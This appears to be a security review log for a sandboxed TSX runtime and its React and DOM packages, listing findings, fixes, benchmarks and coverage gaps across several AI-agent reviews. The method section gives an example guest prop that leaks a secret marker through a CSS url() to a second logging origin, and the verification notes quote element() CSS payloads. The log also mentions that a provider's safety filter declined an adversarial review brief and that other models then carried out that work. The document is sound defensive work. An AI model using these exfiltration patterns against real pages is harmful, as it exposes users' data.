This is how the 2026-12-07 pass found H3 and M6. The scripts are not in the
repository.

1. Write a host page that defines a catalog, maps the tags under test to tag
   names in the registry, and passes a marker value such as `tok_USERDATA` to
   the view as data. Put a cookie, a `localStorage` item, and a hidden form
   field on the page as well.
2. Start two local servers on different ports. One serves the page. The other
   is the second origin: it logs every request it receives.
3. Write one guest view per prop. Each puts the marker into a URL on the
   second origin, for example `mask={"url(" + origin + "/mask?d=" + d.secret + ")"}`.
4. Load one view per page load in Chromium, Firefox, and WebKit through
   Playwright. Hover and click what the view rendered. Record whether the view
   was admitted, what reached the second origin, and whether a script ran.
5. Repeat with the Content Security Policy header the host would ship.

A request at the second origin that carries the marker is a finding. So is
any script the guest wrote that runs in the page.

## Review log

### 2026-12-11 — cross-package security review

Reviewed `8b279a1` in nine areas: core front, binder, VM, boundary, async and
durable, DOM, React, smaller packages, and build and example integration.
The agent-run review used one model, `deepseek-v4.1-flash-1017`, at high
thinking. Implementation used `gpt-6.2-sol`.

An independent audit used `gpt-6.2-astra` at high thinking. It found
five confirmed findings, nine partially correct findings and three refuted
findings (M3, L1 and L6). It re-graded M1 and M2 from Medium to Low. The
final tally was **0 Critical · 1 High · 1 Medium · 12 Low · 3 refuted**.
H1 requires a listener forwarding host-only targets. M4 depends on the
deployment's firewall, provider spend limit, and identity controls.

Browser event projection was checked in Chromium, Firefox and WebKit. The
review also checked 175 VM member and index accesses, 3,000 boundary
conversion cases, 7,000 journal shapes, and 140,000 catalog trees. No guest
acquired host objects, prototypes or execution. The review inspected the
lockfile and deployment configuration. Production settings, registry
advisories and peak browser heap were outside its measured coverage.

### 2026-12-08 — Low-severity follow-up

The follow-up addresses the seven remaining Low findings from the December 6
and December 7 reviews.

| ID  | Change                                                                                                                                                      | Regression coverage                                                    |
| --- | ----------------------------------------------------------------------------------------------------------------------------------------------------------- | ---------------------------------------------------------------------- |
| L1  | Section seeds supply the initial tree and the source. Reevaluation compiles that source with the mount's current imports, limits, and guest modules.        | [Seed reevaluation](../packages/react/test/section-stream.test.ts)     |
| L2  | Catalog diagnostics limit quoted names. Formatted messages escape control and line-separator characters and are capped at 1,024 UTF-16 code units.          | [Repair feedback](../packages/react/test/resolver.test.ts)             |
| L3  | The binder enforces the VM's shared cap of 65,536 slots per function and across linked module constants. Exceeding it reports `SLOT_LIMIT` at compile time. | [Binding limits](../packages/core/test/front.test.ts)                  |
| L4  | The scanner rejects U+2028 and U+2029 as line comment terminators with `TROJAN_SOURCE`.                                                                     | [Scanner diagnostics](../packages/core/test/front.test.ts)             |
| L5  | The journal reader decodes manifest arguments with the wire depth bound before measuring the canonical journal. Invalid arguments report `JOURNAL_INPUT`.   | [Durable manifest validation](../packages/core/test/durable.test.ts)   |
| L6  | Revoking write access on a reattached node clears the slot's owned attributes, variables, and text.                                                         | [Attachment and revocation](../packages/dom/test/dom-scope.test.ts)    |
| L7  | The browser driver refuses writable attachments to `style` and `script` elements before replacing an attachment.                                            | [Writable element checks](../packages/dom/test/browser-driver.test.ts) |

The workspace passed 2,409 tests. The browser suite passed in Chromium,
Firefox and WebKit. Incremental gzip-9 sizes increased by 77 bytes for
`@ts0/core`, 24 bytes for `@ts0/react`, and 115 bytes for `@ts0/dom`.

### 2026-12-07 — built bundle and example host review

The review exercised `28470ea5df068e0c9f53b35b141bcc300728b849` on Node
24.18.0, pnpm 10.34.5, React 19.3.1, Playwright Chromium 159.0.8154.6,
Firefox 159.0 and WebKit 27.2. It covered the built core sync, source,
async and durable entries, the React, DOM and style bundles, Story, URL app,
workbench and the shared gzip link helper.

#### Findings and local regression evidence

| ID  | Severity               | Change                                                                                                                                                                                                                                                                                                                                                                          | Regression evidence                                                                                                                                           |
| --- | ---------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| F1  | High                   | TSX assertion lookahead stops at backticks. Preview measurement advances by at least half the previous prefix length, so measurements together read at most three source lengths. [scan.ts](../packages/core/src/scan.ts) · [stream.ts](../packages/react/src/stream.ts)                                                                                                        | [Scanner interpretation](../packages/core/test/tsx.test.ts) and [preview scheduling across chunk sizes](../packages/react/test/view-stream.test.ts).          |
| F2  | Medium                 | Sync and task switch evaluation pays one fuel unit per declared slot before clearing the frame. A resource-limit error ends further previews. The stream still evaluates the final source. [vm.ts](../packages/core/src/vm.ts) · [stream.ts](../packages/react/src/stream.ts)                                                                                                   | [Exact fuel thresholds for both runners](../packages/core/test/async.test.ts) and [final view recovery](../packages/react/test/view-stream.test.ts).          |
| F3  | Medium                 | Tag checks reserve document IDs and references, form and popover controls, labels, list bindings, slots and customized element names. Links refuse the opener relationship. Raw title entries are refused. Story provides a title component within its SVG catalog. [catalog.ts](../packages/react/src/catalog.ts) · [react-adapter.ts](../packages/react/src/react-adapter.ts) | [Tag admission, mapped tags and animation targets](../packages/react/test/tag-registry.test.tsx) and [Story SVG markup](../examples/story/test/svg.test.tsx). |
| F4  | Medium                 | A fresh host record pays one fuel unit per group of 16 own keys, rounded up, including non-enumerable and undefined-valued properties. Native key enumeration still precedes this charge. [boundary.ts](../packages/core/src/boundary.ts)                                                                                                                                       | [Boundary metrics and fuel exhaustion for skipped keys](../packages/core/test/boundary.test.ts).                                                              |
| F5  | Low                    | The default CSS policy excludes document-scoped transition, anchor, container and timeline names, including their shorthands. The pinned Webref generator applies the same exclusion. [sync-style-properties.mjs](../packages/style/sync-style-properties.mjs) · [style-properties.ts](../packages/style/src/style-properties.ts)                                               | [Default policy property matrix](../packages/style/test/style.test.ts).                                                                                       |
| F6  | Low                    | Story’s generated CSS cannot use standard or vendor-prefixed element-image functions. [guest-css.ts](../examples/story/src/guest-css.ts)                                                                                                                                                                                                                                        | [Generated declaration checks](../examples/story/test/guest-css.test.ts).                                                                                     |
| F7  | Low                    | A default type import followed by a comma requires a braced list. The language reference now distinguishes TSX’s existing call type argument erasure from the TypeScript-only parser. [parse.ts](../packages/core/src/parse.ts)                                                                                                                                                 | [Type-import grammar and TS-mode rejection](../packages/core/test/front.test.ts) and [TSX call syntax](../packages/core/test/tsx.test.ts).                    |
| F8  | Low                    | Direct tags refuse attribution source attributes regardless of spelling, URL or value. [catalog.ts](../packages/react/src/catalog.ts)                                                                                                                                                                                                                                           | [Tag admission and SVG animation targets](../packages/react/test/tag-registry.test.tsx).                                                                      |
| L8  | Medium, previously Low | A mounted view allows 64 suspensions per evaluation cycle. A further suspension reports `SUSPENSION_LIMIT` through the error path. [compile-view.ts](../packages/react/src/compile-view.ts) · [react-adapter.ts](../packages/react/src/react-adapter.ts)                                                                                                                        | [Stateful and stateless React mounts at the retry limit](../packages/react/test/stateful-view.test.tsx).                                                      |

The new findings comprised 0 Critical, 1 High, 3 Medium and 4 Low.
The earlier L8 probe reported about 17,000 evaluations in 500 ms when a
host import threw a fresh promise on each call. The new review observed
the same class of failure with a host that cached each request as required.
That evidence raised L8 to Medium. The reviewer confirmed L1–L7 as Low.
The adapter retains pre-commit counts by view and input identity. A view can
track 64 unfinished initial evaluations with scalar inputs, bounding retained
state if a host abandons them. Object inputs use weak keys.

#### Measurements on the reviewed commit

| Workload                               | Node 24.18.0 | Chromium 159.0.8154.6 | Firefox 159.0 | WebKit 27.2 |
| -------------------------------------- | -----------: | --------------------: | ------------: | ----------: |
| F1, streamed TSX under default limits  |     3,067 ms |              2,262 ms |      2,118 ms |    1,954 ms |
| F2, switch resets under default limits |       737 ms |                874 ms |      1,914 ms |      946 ms |
| F2, raised limits (262K / 1M / 524K)   |     4,778 ms |              4,157 ms |      9,724 ms |    5,796 ms |

F4 took 4,132 ms for repeated references and 494 ms for distinct records.
The repeated-reference case reported 39 of 100,000 fuel units and peak memory
of 1,004 of 65,536 units. L8 took 1,597 ms in Node with React 19.3.1 and JSDOM.
A per-key cached host resource saw 2,001 evaluations, 2,003,000 import calls
and 2,000 unique fetches.

#### What held

| Surface                         | Observed on the reviewed commit                                                                                                                                                                                                                                                                                                                                                                               |
| ------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Core isolation                  | 360 repository cases and 30 additional escape probes. All 390 held. No host object leaked, no prototype changed, and guest code gained no ambient authority.                                                                                                                                                                                                                                                  |
| Boundary fuzzing                | 25,000 programs from seeds 101–105, 5,000 per seed. 22,162 reached the VM. Every error was a Ts0Error.                                                                                                                                                                                                                                                                                                        |
| Cross-realm inputs and recovery | Node vm values, re-entry and recovery from host exceptions held. Oversized strings and arrays reached MEMORY_LIMIT with a reported +480 KB RSS delta. The December 11 pass confirmed that shared graphs below the container ceiling could return at default and hard limits, with trees up to 393,215 nodes. The new egress charge meters each reference.                                                     |
| Async and durable execution     | 12/12 replay, tampering, divergence and abort-race cases held. Replay made zero new host calls. Every tampered journal produced a DurableError. Aborting stopped the second effect.                                                                                                                                                                                                                           |
| React tag rendering             | All 33/33 script and network cases were refused in Chromium 159, Firefox 159 and WebKit 27.2 without CSP. The second-origin logger recorded zero unauthorized requests. No script ran.                                                                                                                                                                                                                        |
| Style policy                    | 746 non-restricted properties × 5 functions (image-set, -webkit-image-set, cross-fade, src and -moz-element) gave 3,730 live declarations across the same three engines. Zero were accepted in the DOM. Zero second-origin requests.                                                                                                                                                                          |
| DOM capabilities                | The policy refused all 21/21 blocked attributes. When a driver threw during a flush, the scope cleared the owned slot and called onDriverError.                                                                                                                                                                                                                                                               |
| Example hosts                   | 50 MB and 100 MB gzip inputs stopped at the 64 KiB output limit (18.3 ms reported). The URL app rejected arbitrary URLs, selectors and rule breakouts, and enforced its 512-class cap. Story chat stripped javascript:, data: and vbscript: links, escaped raw HTML and dropped images. Story CSS refused the tested URLs, -webkit-image-set, variants and selectors. F6 records the element-image exception. |
| Layers and dependencies         | The import check covered 38 files. The typecheck covered 15 of 16 projects. The dependency audit reported zero advisories in published @ts0/* packages.                                                                                                                                                                                                                                                       |

#### Not covered

- React 18 runtime behavior. The review used React 19.3.1.
- Deno, Bun, Cloudflare Workers and mobile browsers on iOS and Android.
- Live HTTPS Attribution Reporting enrollment. The local headless run observed the attribute but no request.
- Deployed infrastructure. The review inspected the Story hosted-chat and chat-quota server code and the site in source only.
- Side channels and microarchitectural timing, live Proxy inputs, pre-mutated host prototypes and arbitrary side effects inside granted host functions.

#### Local build verification

`pnpm format`, `pnpm lint:imports`, `pnpm typecheck`, `pnpm build` and
`pnpm test` passed (2,087 tests). The static export includes both blog routes
in its sitemap. The following sizes are uncompressed bytes measured with
`wc -c packages/*/dist/*.js` before editing and after the workspace build.

| File under `packages/`                              | Reviewed build | Local build |      Delta |
| --------------------------------------------------- | -------------: | ----------: | ---------: |
| `core/dist/async.js`                                |            111 |         111 |          0 |
| `core/dist/chunk-26BYM2XX.js` → `chunk-QZCSB4JI.js` |        250,319 |     250,513 |       +194 |
| `core/dist/chunk-J7SXLPGL.js` → `chunk-KZLBVTE3.js` |         15,313 |      15,313 |          0 |
| `core/dist/durable.js`                              |         16,973 |      16,973 |          0 |
| `core/dist/index.js`                                |            640 |         640 |          0 |
| `core/dist/source.js`                               |          3,566 |       3,566 |          0 |
| `dom/dist/index.js`                                 |         47,601 |      47,601 |          0 |
| `react/dist/index.js`                               |         79,734 |      83,675 |     +3,941 |
| `style/dist/index.js`                               |         22,428 |      22,167 |       −261 |
| **Total**                                           |    **436,685** | **440,559** | **+3,874** |

#### Independent post-fix verification

Gemini 4 Neon re-ran the full Node and cross-browser reproduction suites
against the rebuilt `packages/*/dist` bundles (`440,559` bytes total) and
rebuilt `examples/story/src/guest-css.ts` on 2026-12-07 across Node 24.18.0,
React 19.3.1, Chromium 159.0.8154.6, Firefox 159.0 and WebKit 27.2. All nine
findings (F1–F8 and escalated L8) verified as fixed:

| Workload                                                  |                           Node 24.18.0 |                  Chromium 159.0.8154.6 |                            Firefox 159.0 |                            WebKit 27.2 |
| --------------------------------------------------------- | -------------------------------------: | -------------------------------------: | ---------------------------------------: | -------------------------------------: |
| F1, scan-only 65 KB (`compile(..., { jsx: true })`)       |                     314 ms → **12 ms** |                     248 ms → **20 ms** |                       217 ms → **12 ms** |                     225 ms → **22 ms** |
| F1, streamed TSX under default limits (61,539 chars)      |                   3,067 ms → **54 ms** |                   2,262 ms → **43 ms** |                     2,118 ms → **65 ms** |                   1,954 ms → **49 ms** |
| F2, single sync `call` under default limits (17,000 vars) |                      140 ms → **1 ms** |                      111 ms → **1 ms** |                        257 ms → **1 ms** |                      100 ms → **1 ms** |
| F2, streamed TSX under default limits (4,701 vars)        | 737 ms → **20 ms** (`1` preview error) | 874 ms → **18 ms** (`1` preview error) | 1,914 ms → **19 ms** (`1` preview error) | 946 ms → **27 ms** (`1` preview error) |
| F2, raised limits (262K / 1M / 524K, 65,000 vars)         |                    4,778 ms → **1 ms** |                    4,157 ms → **1 ms** |                      9,724 ms → **1 ms** |                    5,796 ms → **2 ms** |

- **F1 (262 KB hard limit, Node):** 1,241 ms → **17 ms**.
- **F2 (`compileAsync` default, Node):** 322 ms → **< 1 ms** (`FUEL_EXCEEDED`).
- **F3 & F8 (all 3 browser engines):** All 11 tag-registry vectors (`form`,
  `formAction`/`formMethod`, `popoverTarget`, `commandfor`/`command`,
  `htmlFor`, `id`, `name`, `rel="opener"`, top-level `<title>`, and `img`/`a`
  `attributionsrc`) were refused with `INVALID_PROP` or
  `INVALID_CATALOG_INPUT`.
- **F4 (Node, default limits):** Repeated-reference `500 × 60,000`
  undefined-valued keys changed from 4,132 ms allowed (`fuelUsed: 39`) to
  **197 ms refused (`FUEL_EXCEEDED`)**; `500 × 10,000` distinct records changed
  from 494 ms allowed to **129 ms refused (`FUEL_EXCEEDED`)**.
- **F5 (all 3 browser engines):** `viewTransitionName`, `anchorName`,
  `containerName` and `timelineScope` were all refused with
  `DISALLOWED_PROPERTY`.
- **F6 (Story CSS):** Both `[background-image:-moz-element(#host-secret)]` and
  `[background-image:element(#host-secret)]` were refused as forbidden
  functions.
- **F7 (Node):** `import type Foo, 123 from "x"` was refused with
  `SYNTAX_ERROR`.
- **L8 (Node, React 19.3.1, JSDOM, `k = 2000` cached keys):** Changed from
  2,001 renders / 2,003,000 host import calls / 2,000 unique fetches (1,597 ms)
  to **65 renders / 2,145 host import calls / 65 unique fetches**, rendering
  the fallback and reporting `SUSPENSION_LIMIT` via `onError`.

### 2026-12-07 — fixes for the open findings and a probe of rendered output

- **Commit.** `597ab55`.
- **Who.** Claude Fable 5.2 as lead, and Claude Opus 5.5 as lead for the M6
  fix. Claude Opus 5.5 agents at high effort implemented the fixes from a
  written brief for each finding. The lead read each diff, and ran the browser
  probes itself.
- **Method.** One question started the probe: can a view steal data from the
  page or from storage and send it to its own server, for example with
  `url()` in an SVG `fill`? The lead tested reading with 47 guest expressions
  and tested sending with 24 views, as in
  [Probe rendered output in a browser](#5-probe-rendered-output-in-a-browser).
  It also checked which containers stop a style map from covering the page.
- **Result.** 1 High, 1 Medium, and 1 Low were added: H3, M6, and L8. H3 and
  M2 to M6 were fixed in pull request #66. L8 was open at that revision.
- **Limits of this review.** The probe covered `@ts0/react` tag entries and
  one host page. It did not test React 18, server rendering in a browser, or
  the catalogs of other hosts. A script given to a `script` tag entry was not
  run in a browser; the entry is now refused. No allow-listed CSS function was
  tested one by one in a browser: the claim that none loads a resource rests
  on the specifications. Whether a browser resolves a link's host name before
  a click was not measured.
- **Fix verification.** The full check passed on the branch, with `pnpm test`
  run twice and 1,902 tests passing each time. The 28 new refusal tests for
  H3 fail on the commit before them, and 138 of the 278 tag tests fail on the
  commit before M6. The lead ran the two animation views, the `style` view,
  and 32 views for M6 again on the fixed sources in Chromium 159, Firefox 159,
  and WebKit 27.2. Only a clicked link sent a request to the second origin.
  The uppercase-name views were refused in Node with React 19.3.1. The fixes
  for M2 to M5 are covered by unit tests and were not run again in a browser.

### 2026-12-06 — boundary claim and critical flaws

- **Commit.** `18b0875`.
- **Who.** Claude Fable 5.2 as lead with three reviewer agents (core front
  end, React, DOM and style). The lead covered the core runtime and boundary
  and reran the reviewers' proofs. A Codex agent (`gpt-6.1-sol`, high effort)
  implemented the three fixes. The lead read the full diff.
- **Method.** Hand-written escape attempts with a prototype canary checked
  after each one, a seeded program generator, hostile host inputs, timing
  probes for every string and array builtin, cross-engine timing in Chromium
  159, Firefox 159, and WebKit 27.2 through Playwright, and regular expression
  review in every package.
- **Result.** 0 Critical · 2 High · 5 Medium · 7 Low, as listed above. H1, H2,
  and M1 are fixed in pull request #56.
- **Limits of this review.** Agents wrote the tests and judged the results. The
  front-end count of 18.3 million sources comes from one reviewer's run, which
  the lead did not repeat. All timing came from one machine.
- **Fix verification.** On a clean export of the fixed commit, the three
  proofs gave the times in the tables above. 1,592 Node tests and
  3,006 browser tests passed in Chromium 159, Firefox 159, and WebKit
  27.2.

### 2026-12-05 — defensive boundary review

- **Commit.** `e4b9c9c`. Full report:
  [boundary-review.md](boundary-review.md).
- **Who.** A Codex agent (`gpt-6.2-astra`, extra-high effort). A second Codex
  agent implemented the fixes.
- **Method.** The first brief asked for an adversarial review with proofs of
  concept. The model provider's safety filter declined it twice. The review
  that ran was defensive: it read the code, ran the existing suites, and made
  read-only observations. It wrote no new exploit. That limit is why the
  2026-12-06 review went further and found the High findings.
- **Steps.**
  1. Rebase onto `origin/main` and export the commit to a clean directory, as
     in [Repeat the tests](#repeat-the-tests).
  2. Run the build, `pnpm test`, `pnpm lint:imports`, `pnpm typecheck`,
     `pnpm test:browser`, `pnpm check:consumer`, `pnpm build:site`,
     `pnpm test:site`, and `pnpm audit --json`.
  3. Search the examples, site, scripts, and workflows for sinks: `fetch(`,
     `eval(`, `new Function`, `innerHTML`, `dangerouslySetInnerHTML`,
     `localStorage`, `postMessage`, and `process.env`.
  4. Trace the order of work at the boundary. The script bundled `budget.ts`,
     `errors.ts`, and `boundary.ts` with esbuild, wrapped `Reflect.ownKeys`,
     and logged `peakMemory` at each call during `marshalCallArgs`. This
     showed that a record's keys are materialized before its memory check.
  5. Compare public metrics for inputs of growing size. `rows => rows.length`
     used 6 fuel for 4, 16, and 64 rows, which showed that array conversion
     was not charged.
  6. Check the conversion edge cases: typed arrays, boxed numbers, and symbol
     keys return `UNSAFE_DATA`, `NaN` returns `NON_FINITE_NUMBER`, and `-0`
     survives a round trip.
  7. Run the same program on each supported Node major. `toUpperCase` of
     U+A7CF differed between Node 22.19.0 and 24.18.0.
  8. Check that every `file:line` reference in the report resolves, then
     repeat the run after each rebase.
- **Result.** 0 Critical · 0 High · 2 Medium · 3 Low. 1,180 Node tests and
  1,842 browser test executions passed, and the registry audit reported zero
  advisories across 330 dependencies. The fixes merged in pull request #53.

## Not covered

- An external audit, a formal proof of isolation, or a bug bounty.
- Engine bugs in V8, SpiderMonkey, or JavaScriptCore, including JIT flaws that
  an interpreter loop could trigger.
- Side channels: timing, cache, and memory pressure between tenants in one
  process.
- Peak native memory. The ledger counts engine units. The December 7 review
  sampled the change in resident memory for its boundary cases.
- Production hosts: authentication, quotas, storage, and transport.
- Phones and low-end devices. All timing came from one desktop machine.
